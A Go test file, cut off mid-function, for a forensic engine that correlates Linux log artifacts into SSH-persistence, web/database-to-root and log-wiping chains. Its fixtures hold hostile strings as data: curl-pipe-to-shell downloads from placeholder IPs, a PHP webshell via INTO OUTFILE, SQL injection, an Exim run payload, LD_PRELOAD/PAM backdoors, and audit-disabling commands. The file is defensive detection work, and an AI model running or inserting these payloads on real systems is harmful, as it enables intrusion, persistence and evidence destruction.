package correlate

import (
	"fmt"
	"reflect"
	"strings"
	"testing"
	"time"

	"tracefall/internal/hostid"
	"tracefall/internal/model"
)

func linuxTestBaseTime() time.Time {
	return time.Date(2026, 6, 15, 10, 0, 0, 0, time.UTC)
}

func findCorrsByType(corrs []model.Correlation, typ string) []model.Correlation {
	var out []model.Correlation
	for _, c := range corrs {
		if c.Type == typ {
			out = append(out, c)
		}
	}
	return out
}

func containsID(ids []string, target string) bool {
	for _, id := range ids {
		if id == target {
			return true
		}
	}
	return false
}

// ---------- Chain 1: linux_ssh_to_persistence_chain ----------

func TestLinuxSSHToPersistenceChain_ThreeWayAndUndatedSnapshot(t *testing.T) {
	base := linuxTestBaseTime()
	events := []model.Event{
		{
			ID:            "ssh-1",
			CaseID:        "case-l14",
			Host:          "app01.example.test",
			ArtifactType:  model.ArtifactAuthLog,
			EventType:     model.EventLogonSuccess,
			Timestamp:     base,
			User:          "opsadmin",
			ProcessName:   "sshd",
			NetworkSource: "198.51.100.24",
			Extra:         map[string]string{"auth_method": "publickey"},
		},
		{
			ID:           "tty-1",
			CaseID:       "case-l14",
			Host:         "app01",
			ArtifactType: model.ArtifactLinuxAuditLog,
			EventType:    corrEventLinuxAuditTTY,
			Timestamp:    base.Add(15 * time.Minute),
			User:         "opsadmin",
			ProcessName:  "bash",
			Extra: map[string]string{
				"tty_input": "crontab -e && echo '* * * * * /usr/local/bin/syncd' >> /etc/crontab",
			},
		},
		{
			ID:           "cron-1",
			CaseID:       "case-l14",
			Host:         "app01",
			ArtifactType: model.ArtifactLinuxCron,
			EventType:    model.EventLinuxCronEntry,
			// Static config snapshot: zero timestamp.
			FilePath:    "/etc/crontab",
			CommandLine: "/usr/local/bin/syncd --quiet",
		},
	}

	reg := hostid.Build(events)
	corrs := BuildLinuxCrossArtifactChains("case-l14", events, reg)
	got := findCorrsByType(corrs, corrLinuxSSHToPersistence)
	if len(got) != 1 {
		t.Fatalf("expected 1 %s correlation, got %d (%+v)", corrLinuxSSHToPersistence, len(got), got)
	}
	c := got[0]
	for _, wantID := range []string{"ssh-1", "tty-1", "cron-1"} {
		if !containsID(c.EventIDs, wantID) {
			t.Errorf("expected EventIDs %v to include %q", c.EventIDs, wantID)
		}
	}
	if !strings.Contains(strings.ToLower(c.Description), "static configuration snapshot") {
		t.Errorf("expected description to note static snapshot timing, got: %s", c.Description)
	}
	if strings.Contains(c.Description, "0001") {
		t.Errorf("description must never contain year 0001: %s", c.Description)
	}
	if !c.FirstSeen.Equal(base) || !c.LastSeen.Equal(base.Add(15*time.Minute)) {
		t.Errorf("unexpected time bounds FirstSeen=%v LastSeen=%v", c.FirstSeen, c.LastSeen)
	}
}

func TestLinuxSSHToPersistenceChain_UndatedBashHistoryAndSystemdUnit(t *testing.T) {
	base := linuxTestBaseTime()
	events := []model.Event{
		{
			ID:           "wtmp-1",
			CaseID:       "case-l14",
			Host:         "srv02",
			ArtifactType: model.ArtifactWtmp,
			EventType:    model.EventSessionStart,
			Timestamp:    base,
			User:         "deploy",
			Extra:        map[string]string{"login_source": "wtmp", "tty": "pts/0"},
		},
		{
			ID:           "hist-1",
			CaseID:       "case-l14",
			Host:         "srv02",
			ArtifactType: model.ArtifactBashHistory,
			EventType:    model.EventBashHistoryCommand,
			// Undated shell history.
			User:        "deploy",
			CommandLine: "systemctl enable --now update-helper.service",
		},
		{
			ID:           "unit-1",
			CaseID:       "case-l14",
			Host:         "srv02",
			ArtifactType: model.ArtifactLinuxSystemdUnit,
			EventType:    model.EventLinuxSystemdUnit,
			FilePath:     "/etc/systemd/system/update-helper.service",
			CommandLine:  "/usr/local/sbin/update-helper",
		},
	}

	corrs := BuildLinuxCrossArtifactChains("case-l14", events, nil)
	got := findCorrsByType(corrs, corrLinuxSSHToPersistence)
	if len(got) != 1 {
		t.Fatalf("expected 1 correlation with undated bash history + systemd unit, got %d", len(got))
	}
	if !strings.Contains(strings.ToLower(got[0].Description), "undated shell history") {
		t.Errorf("expected undated shell history note in description: %s", got[0].Description)
	}
}

func TestLinuxSSHToPersistenceChain_TwoWayHighSignalBackdoor(t *testing.T) {
	base := linuxTestBaseTime()
	cases := []struct {
		name    string
		persist model.Event
	}{
		{
			name: "pam_backdoor",
			persist: model.Event{
				ID:           "p-pam",
				Host:         "edge01",
				ArtifactType: model.ArtifactLinuxPersistence,
				EventType:    corrEventLinuxPersistenceEntry,
				Extra: map[string]string{
					"persistence_kind": "pam",
					"config_file":      "/etc/pam.d/sshd",
					"module_path":      "/tmp/pam_backdoor.so",
				},
			},
		},
		{
			name: "ld_preload",
			persist: model.Event{
				ID:           "p-ld",
				Host:         "edge01",
				ArtifactType: model.ArtifactLinuxPersistence,
				EventType:    corrEventLinuxPersistenceEntry,
				Extra: map[string]string{
					"persistence_kind": "ld_preload",
					"config_file":      "/etc/ld.so.preload",
					"module_path":      "/usr/local/lib/libhook.so",
				},
			},
		},
		{
			name: "udev_rule",
			persist: model.Event{
				ID:           "p-udev",
				Host:         "edge01",
				ArtifactType: model.ArtifactLinuxPersistence,
				EventType:    corrEventLinuxPersistenceEntry,
				Extra: map[string]string{
					"persistence_kind": "udev",
					"config_file":      "/etc/udev/rules.d/99-net.rules",
					"command":          "/bin/sh -c 'curl http://203.0.113.44/b.sh | sh'",
				},
			},
		},
		{
			name: "authorized_keys",
			persist: model.Event{
				ID:           "p-key",
				Host:         "edge01",
				ArtifactType: model.ArtifactLinuxSSHAuthorizedKeys,
				EventType:    model.EventSSHAuthorizedKey,
				FilePath:     "/root/.ssh/authorized_keys",
				Extra:        map[string]string{"comment": "ops-key@example.test"},
			},
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			events := []model.Event{
				{
					ID:            "ssh-ok",
					Host:          "edge01",
					ArtifactType:  model.ArtifactAuthLog,
					EventType:     model.EventLogonSuccess,
					Timestamp:     base,
					User:          "root",
					ProcessName:   "sshd",
					NetworkSource: "203.0.113.19",
				},
				tc.persist,
			}
			got := findCorrsByType(BuildLinuxCrossArtifactChains("case-l14", events, nil), corrLinuxSSHToPersistence)
			if len(got) != 1 {
				t.Fatalf("case %s: expected 1 correlation, got %d", tc.name, len(got))
			}
			if !containsID(got[0].EventIDs, "ssh-ok") || !containsID(got[0].EventIDs, tc.persist.ID) {
				t.Errorf("case %s: unexpected EventIDs %v", tc.name, got[0].EventIDs)
			}
		})
	}
}

func TestLinuxSSHToPersistenceChain_Negatives(t *testing.T) {
	base := linuxTestBaseTime()

	t.Run("cross_host_no_match", func(t *testing.T) {
		events := []model.Event{
			{ID: "ssh-1", Host: "host-a", ArtifactType: model.ArtifactAuthLog, EventType: model.EventLogonSuccess, Timestamp: base, ProcessName: "sshd"},
			{ID: "tty-1", Host: "host-a", EventType: corrEventLinuxAuditTTY, Timestamp: base.Add(10 * time.Minute), Extra: map[string]string{"tty_input": "id"}},
			{ID: "pam-1", Host: "host-b", EventType: corrEventLinuxPersistenceEntry, Extra: map[string]string{"persistence_kind": "pam", "module_path": "/tmp/evil.so"}},
		}
		if got := findCorrsByType(BuildLinuxCrossArtifactChains("case-l14", events, nil), corrLinuxSSHToPersistence); len(got) != 0 {
			t.Fatalf("expected 0 cross-host correlations, got %d", len(got))
		}
	})

	t.Run("failure_only_without_exec_no_match", func(t *testing.T) {
		events := []model.Event{
			{ID: "fail-1", Host: "host-a", ArtifactType: model.ArtifactLinuxLoginHistory, EventType: model.EventLogonFailure, Timestamp: base, Extra: map[string]string{"login_source": "btmp"}},
			{ID: "pam-1", Host: "host-a", EventType: corrEventLinuxPersistenceEntry, Extra: map[string]string{"persistence_kind": "pam", "module_path": "/tmp/evil.so"}},
		}
		if got := findCorrsByType(BuildLinuxCrossArtifactChains("case-l14", events, nil), corrLinuxSSHToPersistence); len(got) != 0 {
			t.Fatalf("expected 0 correlations for logon failure without exec, got %d", len(got))
		}
	})

	t.Run("exec_outside_4h_window_and_cron_not_high_signal", func(t *testing.T) {
		events := []model.Event{
			{ID: "ssh-1", Host: "host-a", ArtifactType: model.ArtifactAuthLog, EventType: model.EventLogonSuccess, Timestamp: base, ProcessName: "sshd"},
			{ID: "proc-late", Host: "host-a", EventType: model.EventProcessCreate, Timestamp: base.Add(5 * time.Hour), CommandLine: "/bin/sh -c id"},
			{ID: "cron-1", Host: "host-a", EventType: model.EventLinuxCronEntry, CommandLine: "/usr/local/bin/backup.sh"},
		}
		if got := findCorrsByType(BuildLinuxCrossArtifactChains("case-l14", events, nil), corrLinuxSSHToPersistence); len(got) != 0 {
			t.Fatalf("expected 0 correlations when exec is outside window and persistence is cron, got %d", len(got))
		}
	})

	t.Run("windows_logon_ignored", func(t *testing.T) {
		events := []model.Event{
			{ID: "win-1", Host: "srv-win", ArtifactType: model.ArtifactWindowsEventLog, EventType: model.EventLogonSuccess, Timestamp: base, User: "admin"},
			{ID: "pam-1", Host: "srv-win", EventType: corrEventLinuxPersistenceEntry, Extra: map[string]string{"persistence_kind": "pam", "module_path": "/tmp/evil.so"}},
		}
		if got := findCorrsByType(BuildLinuxCrossArtifactChains("case-l14", events, nil), corrLinuxSSHToPersistence); len(got) != 0 {
			t.Fatalf("expected Windows logon not to match Linux SSH chain, got %d", len(got))
		}
	})
}

// ---------- Chain 2: linux_web_or_db_to_root_escalation_chain ----------

func TestLinuxWebDBToRootChain_PositiveVectors(t *testing.T) {
	base := linuxTestBaseTime()

	tests := []struct {
		name    string
		anchor1 model.Event
		anchor2 model.Event
	}{
		{
			name: "mysql_into_outfile_to_ext4_capability",
			anchor1: model.Event{
				ID:        "mysql-1",
				Host:      "db01",
				EventType: corrEventMySQLLogEntry,
				Timestamp: base,
				User:      "webapp",
				Extra: map[string]string{
					"suspicious_sql": "into_outfile",
					"statement":      "SELECT '<?php system($_GET[c]); ?>' INTO OUTFILE '/var/www/html/cache.php'",
				},
			},
			anchor2: model.Event{
				ID:        "cap-1",
				Host:      "db01",
				EventType: corrEventLinuxExt4Capability,
				FilePath:  "/usr/bin/python3.11",
				Extra: map[string]string{
					"capabilities": "cap_setuid+ep",
				},
			},
		},
		{
			name: "web_request_sqli_to_sudoers_nopasswd",
			anchor1: model.Event{
				ID:        "web-1",
				Host:      "web01",
				EventType: model.EventWebRequest,
				Timestamp: base,
				Extra: map[string]string{
					"method": "GET",
					"uri":    "/search.php?id=1+UNION+SELECT+1,load_file('/etc/passwd')",
					"status": "200",
				},
			},
			anchor2: model.Event{
				ID:        "sudo-1",
				Host:      "web01",
				EventType: corrEventLinuxSudoersRule,
				Extra: map[string]string{
					"principal": "www-data",
					"tags":      "NOPASSWD",
					"commands":  "ALL",
				},
			},
		},
		{
			name: "service_user_shell_to_uid0_passwd",
			anchor1: model.Event{
				ID:          "proc-www",
				Host:        "web02",
				EventType:   model.EventProcessCreate,
				Timestamp:   base,
				User:        "www-data",
				ProcessName: "bash",
				CommandLine: "/bin/bash -c 'curl http://192.0.2.55/stage.sh | sh'",
			},
			anchor2: model.Event{
				ID:        "pwd-1",
				Host:      "web02",
				EventType: corrEventLinuxPasswdEntry,
				Extra: map[string]string{
					"username": "svcbackdoor",
					"uid":      "0",
					"is_uid0":  "true",
				},
			},
		},
		{
			name: "postgres_copy_program_to_suspicious_suid",
			anchor1: model.Event{
				ID:          "pg-1",
				Host:        "pg01",
				EventType:   model.EventDatabaseQuery,
				Timestamp:   base,
				User:        "postgres",
				CommandLine: "COPY cmd_out FROM PROGRAM 'curl http://198.51.100.77/p.sh | sh'",
			},
			anchor2: model.Event{
				ID:        "suid-1",
				Host:      "pg01",
				EventType: model.EventFilesystemCreated,
				Timestamp: base.Add(20 * time.Minute),
				FilePath:  "/tmp/.helper",
				Extra: map[string]string{
					"anti_forensic_flag": "suspicious_suid",
					"is_suid":            "true",
				},
			},
		},
		{
			name: "exim_rce_to_tty_sudo_root",
			anchor1: model.Event{
				ID:           "exim-1",
				Host:         "mail01",
				ArtifactType: model.ArtifactEximLog,
				EventType:    model.EventServiceMessage,
				Timestamp:    base,
				ProcessName:  "exim4",
				Extra: map[string]string{
					"exim_payload": "${run{/bin/sh -c 'id'}}",
				},
			},
			anchor2: model.Event{
				ID:        "tty-esc",
				Host:      "mail01",
				EventType: corrEventLinuxAuditTTY,
				Timestamp: base.Add(30 * time.Minute),
				Extra: map[string]string{
					"tty_input": "sudo -i",
					"uid":       "0",
				},
			},
		},
		{
			name: "php_error_sqli_to_proc_chmod_suid",
			anchor1: model.Event{
				ID:        "php-1",
				Host:      "wp01",
				EventType: model.EventPHPError,
				Timestamp: base,
				Extra: map[string]string{
					"php_level": "database_error",
					"sql_query": "SELECT * FROM posts WHERE id=1 UNION SELECT 1,2 INTO OUTFILE '/var/www/html/x.php'",
				},
			},
			anchor2: model.Event{
				ID:          "proc-esc",
				Host:        "wp01",
				EventType:   model.EventProcessCreate,
				Timestamp:   base.Add(45 * time.Minute),
				User:        "root",
				ProcessName: "chmod",
				CommandLine: "chmod +s /tmp/sh_copy",
			},
		},
	}

	for _, tc := range tests {
		t.Run(tc.name, func(t *testing.T) {
			events := []model.Event{tc.anchor1, tc.anchor2}
			got := findCorrsByType(BuildLinuxCrossArtifactChains("case-l14", events, nil), corrLinuxWebDBToRoot)
			if len(got) != 1 {
				t.Fatalf("%s: expected 1 %s correlation, got %d (%+v)", tc.name, corrLinuxWebDBToRoot, len(got), got)
			}
			if !containsID(got[0].EventIDs, tc.anchor1.ID) || !containsID(got[0].EventIDs, tc.anchor2.ID) {
				t.Errorf("%s: unexpected EventIDs %v", tc.name, got[0].EventIDs)
			}
			if strings.Contains(got[0].Description, "0001") {
				t.Errorf("%s: description contains year 0001: %s", tc.name, got[0].Description)
			}
		})
	}
}

func TestLinuxWebDBToRootChain_Negatives(t *testing.T) {
	base := linuxTestBaseTime()

	t.Run("benign_web_request_no_match", func(t *testing.T) {
		events := []model.Event{
			{ID: "w1", Host: "web01", EventType: model.EventWebRequest, Timestamp: base, Extra: map[string]string{"method": "GET", "uri": "/index.html", "status": "200"}},
			{ID: "s1", Host: "web01", EventType: corrEventLinuxSudoersRule, Extra: map[string]string{"principal": "www-data", "tags": "NOPASSWD", "commands": "ALL"}},
		}
		if got := findCorrsByType(BuildLinuxCrossArtifactChains("case-l14", events, nil), corrLinuxWebDBToRoot); len(got) != 0 {
			t.Fatalf("expected 0 correlations for benign web request, got %d", len(got))
		}
	})

	t.Run("allowlisted_newuidmap_and_root_passwd_ignored", func(t *testing.T) {
		events := []model.Event{
			{ID: "m1", Host: "db01", EventType: corrEventMySQLLogEntry, Timestamp: base, Extra: map[string]string{"suspicious_sql": "load_file", "statement": "SELECT LOAD_FILE('/etc/passwd')"}},
			{ID: "c1", Host: "db01", EventType: corrEventLinuxExt4Capability, FilePath: "/usr/bin/newuidmap", Extra: map[string]string{"capabilities": "cap_setuid+ep"}},
			{ID: "p1", Host: "db01", EventType: corrEventLinuxPasswdEntry, Extra: map[string]string{"username": "root", "uid": "0", "is_uid0": "true"}},
		}
		if got := findCorrsByType(BuildLinuxCrossArtifactChains("case-l14", events, nil), corrLinuxWebDBToRoot); len(got) != 0 {
			t.Fatalf("expected 0 correlations for allowlisted cap and root passwd entry, got %d", len(got))
		}
	})

	t.Run("dynamic_escalation_outside_2h_window", func(t *testing.T) {
		events := []model.Event{
			{ID: "m1", Host: "db01", EventType: corrEventMySQLLogEntry, Timestamp: base, Extra: map[string]string{"suspicious_sql": "udf_create", "statement": "CREATE FUNCTION sys_exec RETURNS int SONAME 'udf.so'"}},
			{ID: "p-late", Host: "db01", EventType: model.EventProcessCreate, Timestamp: base.Add(3 * time.Hour), User: "root", CommandLine: "setcap cap_setuid+ep /usr/bin/python3"},
		}
		if got := findCorrsByType(BuildLinuxCrossArtifactChains("case-l14", events, nil), corrLinuxWebDBToRoot); len(got) != 0 {
			t.Fatalf("expected 0 correlations when dynamic priv esc exceeds +2h window, got %d", len(got))
		}
	})

	t.Run("cross_host_no_match", func(t *testing.T) {
		events := []model.Event{
			{ID: "m1", Host: "db01", EventType: corrEventMySQLLogEntry, Timestamp: base, Extra: map[string]string{"suspicious_sql": "priv_grant", "statement": "GRANT ALL PRIVILEGES ON *.* TO 'ops'@'%'"}},
			{ID: "c1", Host: "db02", EventType: corrEventLinuxExt4Capability, FilePath: "/tmp/py", Extra: map[string]string{"capabilities": "cap_sys_admin+ep"}},
		}
		if got := findCorrsByType(BuildLinuxCrossArtifactChains("case-l14", events, nil), corrLinuxWebDBToRoot); len(got) != 0 {
			t.Fatalf("expected 0 cross-host correlations, got %d", len(got))
		}
	})
}

// ---------- Chain 3: linux_timestomp_or_logwipe_chain ----------

func TestLinuxTimestompOrLogWipeChain_PositiveModes(t *testing.T) {
	base := linuxTestBaseTime()

	t.Run("dated_audit_stop_and_logon_within_2h", func(t *testing.T) {
		events := []model.Event{
			{
				ID:        "ak-1",
				Host:      "core01",
				EventType: corrEventLinuxAuditKernel,
				Timestamp: base.Add(25 * time.Minute),
				Extra: map[string]string{
					"audit_type": "SERVICE_STOP",
					"unit":       "auditd.service",
				},
			},
			{
				ID:            "ssh-1",
				Host:          "core01",
				ArtifactType:  model.ArtifactAuthLog,
				EventType:     model.EventLogonSuccess,
				Timestamp:     base,
				User:          "root",
				NetworkSource: "192.0.2.91",
			},
		}
		got := findCorrsByType(BuildLinuxCrossArtifactChains("case-l14", events, nil), corrLinuxTimestompOrLogWipe)
		if len(got) != 1 {
			t.Fatalf("expected 1 correlation, got %d", len(got))
		}
		if !strings.Contains(got[0].Description, "within ±2h") {
			t.Errorf("expected ±2h temporal basis in description: %s", got[0].Description)
		}
	})

	t.Run("undated_inode_timestomp_and_dated_process", func(t *testing.T) {
		events := []model.Event{
			{
				ID:        "ino-1",
				Host:      "core02",
				EventType: corrEventLinuxInodeAnomaly,
				FilePath:  "/usr/sbin/sshd",
				Extra: map[string]string{
					"timestomp_suspect": "true",
					"inode":             "987654",
					"inode_delta":       "42000",
				},
			},
			{
				ID:          "proc-1",
				Host:        "core02",
				EventType:   model.EventProcessCreate,
				Timestamp:   base,
				ProcessName: "touch",
				CommandLine: "touch -r /bin/ls /usr/sbin/sshd",
			},
		}
		got := findCorrsByType(BuildLinuxCrossArtifactChains("case-l14", events, nil), corrLinuxTimestompOrLogWipe)
		if len(got) != 1 {
			t.Fatalf("expected 1 correlation, got %d", len(got))
		}
		if !strings.Contains(strings.ToLower(got[0].Description), "undated") {
			t.Errorf("expected undated basis note in description: %s", got[0].Description)
		}
		if strings.Contains(got[0].Description, "0001") {
			t.Errorf("description must not contain year 0001: %s", got[0].Description)
		}
	})

	t.Run("both_undated_bodyfile_devnull_and_elf_triage", func(t *testing.T) {
		events := []model.Event{
			{
				ID:        "bf-1",
				Host:      "core03",
				EventType: model.EventFilesystemModified,
				FilePath:  "/var/log/auth.log",
				Extra: map[string]string{
					"anti_forensic_flag": "log_devnull_symlink",
					"symlink_target":     "/dev/null",
				},
			},
			{
				ID:        "elf-1",
				Host:      "core03",
				EventType: corrEventLinuxELFTriage,
				FilePath:  "/dev/.implant",
				Extra: map[string]string{
					"anomalies": "rwx_load,upx_packed",
				},
			},
		}
		got := findCorrsByType(BuildLinuxCrossArtifactChains("case-l14", events, nil), corrLinuxTimestompOrLogWipe)
		if len(got) != 1 {
			t.Fatalf("expected 1 correlation for undated bodyfile + undated ELF triage, got %d", len(got))
		}
		if !got[0].FirstSeen.IsZero() || !got[0].LastSeen.IsZero() {
			t.Errorf("expected zero FirstSeen/LastSeen when all events are undated, got %v / %v", got[0].FirstSeen, got[0].LastSeen)
		}
		if strings.Contains(got[0].Description, "0001") {
			t.Errorf("description must never contain year 0001: %s", got[0].Description)
		}
	})

	t.Run("audit_disabled_and_tty", func(t *testing.T) {
		events := []model.Event{
			{
				ID:        "ak-dis",
				Host:      "core04",
				EventType: corrEventLinuxAuditKernel,
				Timestamp: base,
				Extra: map[string]string{
					"audit_type":    "CONFIG_CHANGE",
					"audit_enabled": "0",
					"op":            "set",
				},
			},
			{
				ID:        "tty-wipe",
				Host:      "core04",
				EventType: corrEventLinuxAuditTTY,
				Timestamp: base.Add(-10 * time.Minute),
				Extra:     map[string]string{"tty_input": "auditctl -e 0 && history -c"},
			},
		}
		got := findCorrsByType(BuildLinuxCrossArtifactChains("case-l14", events, nil), corrLinuxTimestompOrLogWipe)
		if len(got) != 1 {
			t.Fatalf("expected 1 correlation for audit_enabled=0 + TTY within ±2h, got %d", len(got))
		}
	})
}

func TestLinuxTimestompOrLogWipeChain_Negatives(t *testing.T) {
	base := linuxTestBaseTime()

	t.Run("dated_outside_2h_window", func(t *testing.T) {
		events := []model.Event{
			{ID: "ak-1", Host: "core01", EventType: corrEventLinuxAuditKernel, Timestamp: base.Add(3 * time.Hour), Extra: map[string]string{"audit_type": "SERVICE_STOP", "unit": "rsyslog.service"}},
			{ID: "ssh-1", Host: "core01", EventType: model.EventLogonSuccess, Timestamp: base, User: "root"},
		}
		if got := findCorrsByType(BuildLinuxCrossArtifactChains("case-l14", events, nil), corrLinuxTimestompOrLogWipe); len(got) != 0 {
			t.Fatalf("expected 0 correlations outside ±2h window, got %d", len(got))
		}
	})

	t.Run("non_logging_service_and_small_inode_delta_ignored", func(t *testing.T) {
		events := []model.Event{
			{ID: "ak-1", Host: "core01", EventType: corrEventLinuxAuditKernel, Timestamp: base, Extra: map[string]string{"audit_type": "SERVICE_STOP", "unit": "cron.service"}},
			{ID: "ino-1", Host: "core01", EventType: corrEventLinuxInodeAnomaly, Extra: map[string]string{"timestomp_suspect": "false", "inode_delta": "15"}},
			{ID: "ssh-1", Host: "core01", EventType: model.EventLogonSuccess, Timestamp: base, User: "root"},
		}
		if got := findCorrsByType(BuildLinuxCrossArtifactChains("case-l14", events, nil), corrLinuxTimestompOrLogWipe); len(got) != 0 {
			t.Fatalf("expected 0 correlations for benign service stop and small inode delta, got %d", len(got))
		}
	})

	t.Run("cross_host_no_match", func(t *testing.T) {
		events := []model.Event{
			{ID: "bf-1", Host: "core01", EventType: model.EventFilesystemModified, FilePath: "/var/log/syslog", Extra: map[string]string{"anti_forensic_flag": "zeroed_log_file"}},
			{ID: "ssh-1", Host: "core02", EventType: model.EventLogonSuccess, Timestamp: base, User: "root"},
		}
		if got := findCorrsByType(BuildLinuxCrossArtifactChains("case-l14", events, nil), corrLinuxTimestompOrLogWipe); len(got) != 0 {
			t.Fatalf("expected 0 cross-host correlations, got %d", len(got))
		}
	})
}

// ---------- Secret Redaction, Caps, Determinism, Non-Mutation, Run() Integration ----------

func TestLinuxCrossArtifactChains_SecretRedaction(t *testing.T) {
	base := linuxTestBaseTime()
	secrets := []string{
		"SynthSSHPass99",
		"SynthSQLSecret42",
		"SynthURLToken88",
		"SynthChpasswd77",
	}

	events := []model.Event{
		// Chain 1: SSH + TTY with sshpass secret + udev with URL userinfo secret.
		{
			ID:           "c1-ssh",
			Host:         "redact01",
			ArtifactType: model.ArtifactAuthLog,
			EventType:    model.EventLogonSuccess,
			Timestamp:    base,
			User:         "ops",
			ProcessName:  "sshd",
		},
		{
			ID:        "c1-tty",
			Host:      "redact01",
			EventType: corrEventLinuxAuditTTY,
			Timestamp: base.Add(2 * time.Minute),
			Extra: map[string]string{
				"tty_input": "sshpass -p SynthSSHPass99 ssh ops@198.51.100.12",
			},
		},
		{
			ID:        "c1-udev",
			Host:      "redact01",
			EventType: corrEventLinuxPersistenceEntry,
			Extra: map[string]string{
				"persistence_kind": "udev",
				"command":          "curl https://deploy:SynthURLToken88@repo.example.test/p.sh | sh",
			},
		},
		// Chain 2: MySQL user_create with IDENTIFIED BY secret + sudoers.
		{
			ID:        "c2-mysql",
			Host:      "redact02",
			EventType: corrEventMySQLLogEntry,
			Timestamp: base,
			Extra: map[string]string{
				"suspicious_sql": "user_create",
				"statement":      "CREATE USER 'backdoor'@'%' IDENTIFIED BY 'SynthSQLSecret42'",
			},
		},
		{
			ID:        "c2-sudo",
			Host:      "redact02",
			EventType: corrEventLinuxSudoersRule,
			Extra: map[string]string{
				"principal": "mysql",
				"tags":      "NOPASSWD",
				"commands":  "ALL",
			},
		},
		// Chain 3: Audit disable + TTY with chpasswd secret.
		{
			ID:        "c3-ak",
			Host:      "redact03",
			EventType: corrEventLinuxAuditKernel,
			Timestamp: base,
			Extra: map[string]string{
				"audit_type":    "CONFIG_CHANGE",
				"audit_enabled": "0",
			},
		},
		{
			ID:        "c3-tty",
			Host:      "redact03",
			EventType: corrEventLinuxAuditTTY,
			Timestamp: base.Add(1 * time.Minute),
			Extra: map[string]string{
				"tty_input": `echo "root:SynthChpasswd77" | chpasswd`,
			},
		},
	}

	corrs := BuildLinuxCrossArtifactChains("case-redact", events, nil)
	if len(corrs) != 3 {
		t.Fatalf("expected 3 correlations (1 per chain type), got %d", len(corrs))
	}
	for _, c := range corrs {
		combined := c.Title + " " + c.Description
		for _, secret := range secrets {
			if strings.Contains(combined, secret) {
				t.Errorf("correlation %s leaked secret %q in text: %s", c.Type, secret, combined)
			}
		}
		if !strings.Contains(combined, "<redacted>") {
			t.Errorf("correlation %s expected <redacted> placeholder in text: %s", c.Type, combined)
		}
	}
}

func TestLinuxCrossArtifactChains_BoundsAndAnchorPinning(t *testing.T) {
	base := linuxTestBaseTime()

	// 1) Verify EventIDs cap (25) retains pinned auth + exec + undated persistence anchors.
	var burst []model.Event
	burst = append(burst, model.Event{
		ID:           "auth-anchor",
		Host:         "burst01",
		ArtifactType: model.ArtifactAuthLog,
		EventType:    model.EventLogonSuccess,
		Timestamp:    base,
		ProcessName:  "sshd",
	})
	for i := 0; i < 35; i++ {
		burst = append(burst, model.Event{
			ID:          fmt.Sprintf("exec-%02d", i),
			Host:        "burst01",
			EventType:   model.EventProcessCreate,
			Timestamp:   base.Add(time.Duration(i+1) * time.Minute),
			CommandLine: fmt.Sprintf("/bin/sh -c 'echo step-%d'", i),
		})
	}
	burst = append(burst, model.Event{
		ID:          "cron-anchor",
		Host:        "burst01",
		EventType:   model.EventLinuxCronEntry,
		CommandLine: "/usr/local/bin/beacon",
	})

	gotBurst := findCorrsByType(BuildLinuxCrossArtifactChains("case-cap", burst, nil), corrLinuxSSHToPersistence)
	if len(gotBurst) != 1 {
		t.Fatalf("expected 1 burst correlation, got %d", len(gotBurst))
	}
	if len(gotBurst[0].EventIDs) != maxLinuxChainEventIDs {
		t.Fatalf("expected EventIDs capped at %d, got %d", maxLinuxChainEventIDs, len(gotBurst[0].EventIDs))
	}
	for _, must := range []string{"auth-anchor", "exec-00", "cron-anchor"} {
		if !containsID(gotBurst[0].EventIDs, must) {
			t.Errorf("expected pinned anchor %q to survive 25-ID cap, got %v", must, gotBurst[0].EventIDs)
		}
	}

	// 2) Verify per-chain-type cap (50 hosts max out of 60).
	var manyHosts []model.Event
	for i := 0; i < 60; i++ {
		host := fmt.Sprintf("linhost-%03d", i)
		manyHosts = append(manyHosts,
			model.Event{
				ID:        fmt.Sprintf("af-%03d", i),
				Host:      host,
				EventType: corrEventLinuxAuditKernel,
				Timestamp: base,
				Extra:     map[string]string{"audit_type": "SERVICE_STOP", "unit": "auditd"},
			},
			model.Event{
				ID:        fmt.Sprintf("act-%03d", i),
				Host:      host,
				EventType: model.EventLogonSuccess,
				Timestamp: base.Add(5 * time.Minute),
				User:      "root",
			},
		)
	}
	gotMany := findCorrsByType(BuildLinuxCrossArtifactChains("case-cap", manyHosts, nil), corrLinuxTimestompOrLogWipe)
	if len(gotMany) != maxLinuxChainsPerType {
		t.Fatalf("expected chain count capped at %d, got %d", maxLinuxChainsPerType, len(gotMany))
	}
}

func TestLinuxCrossArtifactChains_RunIntegrationDeterminismAndNoMutation(t *testing.T) {
	base := linuxTestBaseTime()
	events := []model.Event{
		// Chain 1 on web01
		{ID: "e1", CaseID: "case-e2e", Host: "web01", ArtifactType: model.ArtifactAuthLog, EventType: model.EventLogonSuccess, Timestamp: base, User: "ops", ProcessName: "sshd", NetworkSource: "198.51.100.10"},
		{ID: "e2", CaseID: "case-e2e", Host: "web01", EventType: corrEventLinuxAuditTTY, Timestamp: base.Add(4 * time.Minute), Extra: map[string]string{"tty_input": "echo /tmp/evil.so > /etc/ld.so.preload"}},
		{ID: "e3", CaseID: "case-e2e", Host: "web01", EventType: corrEventLinuxPersistenceEntry, Extra: map[string]string{"persistence_kind": "ld_preload", "module_path": "/tmp/evil.so"}},
		// Chain 2 on db01
		{ID: "e4", CaseID: "case-e2e", Host: "db01", EventType: corrEventMySQLLogEntry, Timestamp: base.Add(10 * time.Minute), Extra: map[string]string{"suspicious_sql": "into_outfile", "statement": "SELECT 1 INTO OUTFILE '/tmp/x'"}},
		{ID: "e5", CaseID: "case-e2e", Host: "db01", EventType: corrEventLinuxExt4Capability, FilePath: "/usr/bin/python3", Extra: map[string]string{"capabilities": "cap_setuid+ep"}},
		// Chain 3 on app01
		{ID: "e6", CaseID: "case-e2e", Host: "app01", EventType: corrEventLinuxInodeAnomaly, FilePath: "/usr/bin/ls", Extra: map[string]string{"timestomp_suspect": "true", "inode": "500123", "inode_delta": "35000"}},
		{ID: "e7", CaseID: "case-e2e", Host: "app01", EventType: model.EventSessionStart, ArtifactType: model.ArtifactWtmp, Timestamp: base.Add(20 * time.Minute), User: "root"},
	}

	// Snapshot original slice to prove non-mutation.
	orig := make([]model.Event, len(events))
	copy(orig, events)

	out1 := Run("case-e2e", events)
	if !reflect.DeepEqual(events, orig) {
		t.Fatalf("correlate.Run mutated input events slice")
	}

	for _, wantType := range []string{corrLinuxSSHToPersistence, corrLinuxWebDBToRoot, corrLinuxTimestompOrLogWipe} {
		got := findCorrsByType(out1, wantType)
		if len(got) != 1 {
			t.Fatalf("Run(): expected 1 correlation of type %s, got %d", wantType, len(got))
		}
		if got[0].ID == "" {
